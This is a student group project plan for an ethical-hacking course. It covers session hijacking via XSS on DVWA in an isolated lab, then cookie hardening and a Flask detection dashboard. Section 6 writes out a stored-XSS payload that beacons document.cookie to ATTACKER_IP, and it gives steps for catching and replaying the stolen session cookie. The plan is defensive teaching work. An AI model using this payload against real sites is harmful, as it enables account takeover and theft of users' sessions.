# Session Hijacking — Project Scope & Implementation Plan

**Ethical Hacking course · Group mini-project** · Nov 20, 2026 · prepared with @islem

## 1. Project at a glance

**Concept:** *SessionGuard — Session Hijacking: Vulnerability, Defense & Detection.* We steal a logged-in user's session cookie through a Cross-Site Scripting (XSS) flaw, replay it to take over their account without a password, then harden the app and show the same attack failing.

**One-line pitch:** "Your password protects your login — but not your session. We show how an attacker takes over an authenticated session, and the four settings that stop them."

**Why this fits the brief:**

| Requirement | How the project meets it |
| --- | --- |
| Theory + practical | \~8 min theory (how sessions and hijacking work) + \~9 min live demo (attack, then defense) |
| Group project | Four clear roles: attacker, victim, defender/analyst, narrator (see section 8) |
| 15–20 minutes | Timed run-sheet totals \~18 min with buffer (see section 9) |
| Intermediate level | XSS → cookie theft → replay is the canonical web-session attack: more than packet-sniffing basics, less than kernel or protocol exploitation |
| Good *ethical* hacking | Isolated lab, deliberately vulnerable target, and — crucially — we end on defense and detection, not just the exploit |

**The key differentiator:** most student projects stop at "we stole the cookie." Ours shows the attack *and* fixes the vulnerability live, which is what separates ethical hacking from just hacking.

## 2. Finalized scope

**In scope — the core demo (must-have):**

1. A deliberately vulnerable web app (DVWA) running on an isolated victim machine.
2. **Attack A — XSS cookie theft:** inject a script into DVWA, capture the victim's `PHPSESSID` session cookie to an attacker-controlled listener, and replay it to gain authenticated access as the victim.
3. **Defense:** harden the session (HttpOnly, Secure, SameSite cookie flags; HTTPS; session regeneration) and re-run Attack A to show it now fails.

**SessionGuard — custom build components (now part of the core project):**

- **Detection engine (Flask + SQLite):** ingest the lab's Apache logs and raise alerts on two rules — one session ID seen from two IPs, and a mid-session User-Agent change.
- **Dashboard (Bootstrap + Chart.js):** show session activity, alert history, and the attack→fix mapping.

**In scope — if time allows (nice-to-have, keep as backup slides):**

4. **Attack B — network sniffing / sidejacking:** capture a session cookie sent over plain HTTP using Wireshark, to illustrate the "in transit" vector. Quick to show, reinforces why HTTPS matters.
5. **Attack C — session fixation:** plant a known session ID before login and reuse it after. Good as a 60-second conceptual mention if the live demo runs short.

**Explicitly out of scope** (state this in the presentation so the boundaries look deliberate):

- No attacks against any system we do not own — everything runs on our isolated lab network.
- No real malware, keyloggers, or credential-stealing tools aimed at real users.
- No TCP/IP sequence-number hijacking or 5G/mobile session attacks — interesting but beyond the time budget and intermediate level.
- No phishing of real people or reverse-proxy (AiTM) infrastructure.

**Target vulnerable app:** DVWA (Damn Vulnerable Web Application) is the recommended target — it is purpose-built for this, widely documented, and ships the exact reflected/stored XSS and weak-session features we need. Alternatives if you prefer a self-contained option: *CookieJar Lab* (Docker-based session-replay lab) or a small custom PHP page you write yourselves (strongest for originality marks).

## 3. Theoretical background (your theory slides)

**Core idea:** a session token is a *bearer credential* — whoever holds it is treated as the logged-in user. Session hijacking is the takeover of an authenticated session by someone who steals, forges, or predicts that token ([CrowdStrike](https://www.crowdstrike.com/en-us/cybersecurity-101/cyberattacks/session-hijacking/)). Because the attack happens *after* login, it needs no password and bypasses multi-factor authentication ([Gcore](https://gcore.com/learning/what-is-session-hijacking)).

**Where trust in a token can fail — the session lifecycle.** A clean way to structure the theory is to walk the token from birth to replay ([Abnormal Security](https://abnormal.ai/learning/types-of-session-hijacking)):

1. **At issuance** — the attacker plants or guesses the ID *before* it becomes secret (session fixation, token prediction).
2. **In transit** — the cookie travels in cleartext unless TLS carries it, so it can be sniffed (sidejacking).
3. **In the browser / on the endpoint** — the token is read out of storage via XSS or malware.
4. **In replay** — a captured token is reused from the attacker's machine, even through modern reverse-proxy phishing.

**Main attack types to cover:**

| Attack | How it works | Lifecycle stage | Primary defense |
| --- | --- | --- | --- |
| XSS cookie theft | Injected script reads `document.cookie` and sends it to the attacker | Browser | `HttpOnly` flag, input/output encoding, CSP |
| Session sniffing (sidejacking) | Capture the cookie from unencrypted network traffic | In transit | HTTPS everywhere, `Secure` flag |
| Session fixation | Victim is tricked into using an attacker-chosen session ID | Issuance | Regenerate session ID on login |
| Session ID prediction | Weak/sequential IDs are guessed | Issuance | Long, random, high-entropy tokens |
| Man-in-the-middle / AiTM | Proxy relays traffic and captures the token | In transit / replay | HTTPS, HSTS, token binding |

**Why it matters (impact slide):** with a valid token an attacker acts with the victim's full privileges — reading data, moving money, changing settings — and the activity looks legitimate because it comes from an authenticated session, so it often goes undetected until damage is done ([Gcore](https://gcore.com/learning/what-is-session-hijacking); [CrowdStrike](https://www.crowdstrike.com/en-us/cybersecurity-101/cyberattacks/session-hijacking/)).

## 4. Prior work — what already exists

The [GitHub `session-hijacking` topic](https://github.com/topics/session-hijacking) lists \~66 repositories. They fall into four buckets, which tells us where the crowded ground is and where we can stand out.

| Repository | What it is | Lang | Relevance to us |
| --- | --- | --- | --- |
| [doyensec/Session-Hijacking-Visual-Exploitation](https://github.com/doyensec/Session-Hijacking-Visual-Exploitation) | Visual exploitation of hijacking via XSS (most-starred, \~221★) | JS | Closest to our core demo — study it for the attack flow |
| [snsttr/diwa](https://github.com/snsttr/diwa) | Deliberately insecure web app for practice | PHP | Alternative target to DVWA |
| [cyberdesserts CookieJar Lab](https://github.com/cyberdesserts/cookiejar-lab) | Docker lab showing cookie theft bypassing passwords, 2FA, even OAuth | — | Strong self-contained backup target |
| [hexrom/CookieHeist](https://github.com/hexrom/CookieHeist) | PHP scripts that steal cookies through XSS | PHP | Reference for the attacker-side listener |
| [modzero/mod0cookiedealer](https://github.com/modzero/mod0cookiedealer) | Demonstrates exploiting missing cookie flags | JS | Directly supports our *defense* section |
| [abhik1505040/TCP\_Session\_Hijacking](https://github.com/abhik1505040/TCP_Session_Hijacking) | TCP-level session hijack demo | C++ | Network-layer variant (out of our scope) |
| [isarmadfarooq/tcp-ip-attack-lab](https://github.com/isarmadfarooq/tcp-ip-attack-lab) | SEED Labs TCP/IP attacks incl. session hijacking | C | Good theory reference for the network layer |
| CEH v13 notes & PDF reports (several repos) | Study material | — | Align our terminology to the CEH module |

**Common themes across the topic:** vulnerable-by-design labs (DVWA, diwa, SEED), study notes (CEH v13), and offensive cookie-stealers (CookieHeist, ghost-stealer). XSS is by far the most common vector shown, followed by cookie theft and CSRF.

**The gap we fill:** almost every repo demonstrates the *attack* only. Very few pair the exploit with a live, on-stage *fix* and a detection angle. That attack-then-defense arc is our originality hook and the thing that reads as genuinely *ethical* hacking.

**Note on reuse:** cite any repo you borrow from. Tools like doyensec's framework are built for *authorized* testing — using one to understand the flow is fine; the project is stronger if your attacker-side listener and defense config are your own work.

## 5. Lab environment & tools

**Topology:** two virtual machines on an **isolated host-only / internal network** (no internet, no bridge to the real LAN). This is the single most important ethical control — nothing can escape the lab.

- **Attacker VM** — Kali Linux. Runs the cookie-catcher listener and Burp Suite.
- **Victim VM** — Linux host running DVWA (via Docker or XAMPP), plus a browser logged into DVWA.
- A third "attacker browser" (can be on the Kali VM) where the stolen cookie is replayed.

**Software stack:**

| Tool | Role in the demo |
| --- | --- |
| VirtualBox or VMware | Hosts the VMs; set network to Host-Only/Internal |
| Kali Linux | Attacker platform |
| DVWA | The deliberately vulnerable target app |
| Docker or XAMPP | Serves DVWA (MySQL + PHP + Apache) |
| Burp Suite (Community) | Intercepts requests, shows/edits the cookie |
| Browser DevTools + a Cookie-Editor extension | Inspect `document.cookie`; inject the stolen cookie for replay |
| `python3 -m http.server` or `netcat` | The attacker's listener that catches the exfiltrated cookie |
| Wireshark | *(optional Attack B)* capture the cookie over plain HTTP |

**SessionGuard stack:** Flask + Python (detection), SQLite (event store), Bootstrap + Chart.js (dashboard), Git/GitHub (collaboration). Run these on an analyst machine; keep the lab host-only.

**Why DVWA:** it has an adjustable security level (Low → Impossible). Set it to **Low** to demonstrate the attack, then show the **High/Impossible** source code — DVWA literally ships the secure version of the same code, which makes the defense comparison effortless and credible.

**Snapshot everything** before the demo so you can reset instantly if something breaks on stage.

## 6. The attack demonstration (Attack A)

**Goal:** possession of the victim's `PHPSESSID` cookie grants authenticated access — no password needed.

**Setup:** DVWA security set to **Low**; attacker listener running on the Kali VM; victim logged into DVWA as `admin`.

1. **Show the session cookie exists.** In the victim browser, open DevTools → Application → Cookies, and point out `PHPSESSID`. Explain: this one string *is* the logged-in identity.
2. **Start the attacker listener.** On Kali, run a simple catcher, e.g. `python3 -m http.server 8000` (or a tiny PHP/`nc` script that logs incoming requests). This is where stolen cookies will land.
3. **Inject the XSS payload.** In a DVWA field that reflects or stores input (the XSS modules), submit a script that sends the cookie to the listener. The standard teaching payload is a one-liner that reads `document.cookie` and appends it to a request aimed at the attacker's IP, for example an image beacon: `<script>new Image().src="http://ATTACKER_IP:8000/?c="+document.cookie</script>`. Use **stored XSS** so the payload fires for any visitor — it is the more realistic and impressive version.
4. **Trigger as the victim.** Switch to the victim browser and visit the page holding the injected script (stored XSS fires automatically; for reflected XSS, the victim clicks a crafted link).
5. **Capture the cookie.** Back on Kali, the listener log now shows a request containing the victim's `PHPSESSID`. This is the exfiltration moment — pause and narrate it.
6. **Replay / take over the session.** In the attacker browser, open DevTools (or Cookie-Editor) and overwrite your own `PHPSESSID` with the stolen value, or use Burp to swap it into a request. Reload DVWA — you are now logged in **as the victim**, without ever seeing the password.
7. **Prove the takeover.** Perform an action only the victim should be able to do (view the admin area, change a setting) to make the impact concrete.

**Record a backup video** of this whole sequence. Live demos fail on stage — a pre-recorded run means you never lose the room.

**Narration tip:** after step 6, say the line: *"The server can't tell us apart. To it, the cookie is the user."* That sentence is the whole point of the project.

## 7. The defense demonstration (the ethical payoff)

Re-run Attack A after applying each fix, so the audience *sees* the exploit die. This is the half that earns the "ethical" in ethical hacking.

**Fix 1 — `HttpOnly` flag (the headline defense).** Set the session cookie to `HttpOnly` so JavaScript can no longer read it. Re-run step 3–5: `document.cookie` no longer returns the session ID, and the listener catches nothing. *This single flag defeats the whole XSS-theft chain.*

**Fix 2 — `Secure` flag + HTTPS.** Mark the cookie `Secure` and serve over TLS so it is never sent in cleartext. This is the fix for Attack B (sniffing). Tie it back: the sidejacking capture only worked because traffic was plain HTTP.

**Fix 3 — `SameSite` attribute.** `SameSite=Lax` or `Strict` stops the cookie riding along on cross-site requests, cutting CSRF-style session abuse.

**Fix 4 — regenerate the session ID on login.** `session_regenerate_id()` after authentication defeats **session fixation** (Attack C): any ID the attacker planted is thrown away the moment the victim logs in.

**Supporting controls to mention:** short idle timeouts and logout that truly destroys the server-side session; binding sessions to context (IP/User-Agent) with care; long, random, high-entropy token generation.

**Detection angle (bonus marks):** explain how a defender *spots* a hijack even when it succeeds — the same session ID suddenly active from two IPs or geographies, an abrupt User-Agent change mid-session, or impossible-travel logins. Show one line from an access log where the victim's session appears from the attacker's IP.

**Close with the mapping table — one slide that ties it all together:**

| Attack | Root cause | The fix you demoed |
| --- | --- | --- |
| XSS cookie theft | Cookie readable by JS | `HttpOnly` + output encoding / CSP |
| Sniffing / sidejacking | Cleartext transport | HTTPS + `Secure` flag |
| Session fixation | ID survives login | `session_regenerate_id()` |
| CSRF session abuse | Cross-site cookie sending | `SameSite` |

## 8. Group roles & division of labor

Built for a four-person team — merge roles if you are three, split the defense/detection work if you are five. Everyone should understand the whole flow so questions can go to anyone.

| Role | Owns (build phase) | Owns (on stage) |
| --- | --- | --- |
| **Attacker** | Kali setup, XSS payload, listener script | Runs the live attack, narrates each step |
| **Victim / Target** | DVWA install, isolated network, snapshots | Drives the victim browser, triggers the payload |
| **Defender / Analyst** | Hardening config, detection log example, mapping table | Applies fixes live, shows the attack failing |
| **Narrator / PM** | Slides, script, timing, backup video, report | Opens and closes, handles theory + Q&A, keeps time |

**SessionGuard build ownership:** the Defender/Analyst writes the Flask detection rules; the Narrator/PM builds the dashboard (swap by who codes). All four commit to one GitHub repo.

**Shared deliverables everyone contributes to:** the slide deck, the written report, and a rehearsal the day before.

**Pairing for resilience:** have the Narrator able to run the attack too, so a sick teammate on the day doesn't sink the demo.

## 9. Presentation run-sheet (18 min + buffer)

| # | Segment | Who | Min |
| --- | --- | --- | --- |
| 1 | Hook + what is session hijacking (the "cookie = identity" idea) | Narrator | 2 |
| 2 | Theory: session lifecycle + attack types table | Narrator | 3 |
| 3 | Impact: why it bypasses passwords and MFA | Narrator | 1.5 |
| 4 | Lab setup overview (1 slide, keep it short) | Victim | 1 |
| 5 | **Live Attack A:** inject → capture → replay → takeover | Attacker + Victim | 5 |
| 6 | **Live Defense:** apply HttpOnly etc., attack now fails | Defender | 3 |
| 7 | Detection + attack→fix mapping slide | Defender | 1.5 |
| 8 | Ethics, limitations, conclusion | Narrator | 1 |
| 9 | Q&A | All | buffer |

**Add to the run-sheet:** after segment 6, a \~2-min SessionGuard demo — the dashboard lights up with the "same session, two IPs" alert from the attack you just ran. Trim theory \~1 min to hold 15–20.

**Timing discipline:** the live demo (segments 5–6) is where time overruns. Rehearse it to a hard 8 minutes. If the live attack misbehaves, cut to the backup video immediately rather than debugging on stage.

**Slide count:** aim for \~12–15 slides. Theory is slides; the attack and defense are *screen-shared live terminals/browsers*, not slides — don't narrate a screenshot when you can show the real thing.

## 10. Timeline & milestones

The recommended 10-day schedule — shift the day numbers to land on your real deadline.

| Days | Work |
| --- | --- |
| 1–2 | VMware/VirtualBox setup, isolated network, DVWA, initial research |
| 3 | Session-security theory + controlled vulnerability demos |
| 4–5 | Defensive configuration + comparison tests |
| 6–7 | Flask detection engine + SQLite event storage |
| 8 | Dashboard + integration |
| 9 | Testing, screenshots, report, presentation |
| 10 | Rehearsal + backup demo |

**Critical path:** the lab must work before the attack can be built, and the attack must work before the defense can be shown. Get the lab stood up first — it is where unexpected setup problems hide. Record the backup video as soon as Attack A works, not the night before.

## 11. Deliverables & grading checklist

**Deliverables to hand in / present:**

- Slide deck (theory + setup + mapping).
- Live demo (attack + defense), with a recorded backup video.
- Written report: setup steps, attack walkthrough with screenshots, defenses, and references.

**Checklist to maximize marks:**

- [ ] Clear theory that defines the attack and places it in the session lifecycle.
- [ ] A working, visible live attack (not just slides) — the "wow" moment.
- [ ] The defense demonstrated live, with the attack shown failing afterwards.
- [ ] A detection angle (how a blue team would catch it).
- [ ] Explicit ethics framing: isolated lab, authorized target, scope boundaries.
- [ ] Every member can answer a question about any part.
- [ ] Sources and any reused code cited.
- [ ] Timed to 15–20 minutes with a buffer for Q&A.
- [ ] Backup video ready in case the live demo fails.

**Three things that separate a top project from an average one:** (1) attack *and* defense, not just the exploit; (2) a live demo that actually runs; (3) a confident, well-rehearsed narration where the team clearly understands *why* the attack works, not just the steps.

## 12. Ethics, legal & safety

This is an ethical hacking course, so the ethics are graded too — make them visible, don't leave them implied.

- **Authorized targets only.** Everything runs against DVWA, which exists to be attacked, on hardware you own.
- **Isolated network.** Host-only / internal networking means no payload or scan can reach the real internet or campus LAN. Say this on stage.
- **No real victims.** The "victim" is your own browser session. No real users, accounts, or third-party sites are touched.
- **Responsible disclosure.** Mention the real-world norm: a tester who finds this reports it privately to the owner and gives them time to fix it before any public mention.
- **Legal note.** Doing any of this against a system you do not own or have written permission to test is a crime in most jurisdictions (unauthorized access / computer-misuse laws). One slide stating this shows maturity.
- **Payload hygiene.** Keep the XSS payload scoped to exfiltrating a cookie in your lab; don't wire it to anything that could persist or spread.

A single closing ethics slide — *authorized, isolated, no real victims, disclose responsibly* — is worth including explicitly.

## 13. References & sources

**Concepts & attack types**

- [CrowdStrike — What is session hijacking?](https://www.crowdstrike.com/en-us/cybersecurity-101/cyberattacks/session-hijacking/)
- [Gcore — Session Hijacking: Definition, Types & Prevention](https://gcore.com/learning/what-is-session-hijacking)
- [Abnormal Security — Types of session hijacking (lifecycle view)](https://abnormal.ai/learning/types-of-session-hijacking)
- [Okta — Session Hijacking Attack: Definition, Damage & Defense](https://www.okta.com/en-us/identity-101/session-hijacking/)

**Prior projects & labs**

- [GitHub topic: session-hijacking (\~66 repos)](https://github.com/topics/session-hijacking)
- [doyensec/Session-Hijacking-Visual-Exploitation](https://github.com/doyensec/Session-Hijacking-Visual-Exploitation)
- [CookieJar Lab — Docker session-replay lab](https://github.com/cyberdesserts/cookiejar-lab)
- [modzero/mod0cookiedealer — missing cookie flags](https://github.com/modzero/mod0cookiedealer)

**Hands-on walkthroughs (for the attack build)**

- [Cloud Academy / QA — OWASP XSS → steal a session cookie in DVWA](https://platform.qa.com/lab/owasp-exercises-cross-site-scripting-attack/)
- [Pluralsight — Ethical Hacking: Session Hijacking (intermediate lab)](https://www.pluralsight.com/labs/aws/lab-ethical-hacking-session-hijacking)
- [Hacktivity — Web Security: Sessions and Cookies (DVWA/WebGoat)](https://cliffe.github.io/HacktivityLabSheets/labs/web_security/2-sessions-and-cookies)
- [DVWA 1.9+ — Weak Session Cookie analysis with Burp Suite](https://medium.com/hacker-toolbelt/dvwa-1-9-weak-session-cookie-analysis-with-burp-suite-c55399a26f0f)

*Sources checked 2026-11-20. Tie your terminology to the CEH session-hijacking module if your course follows CEH.*
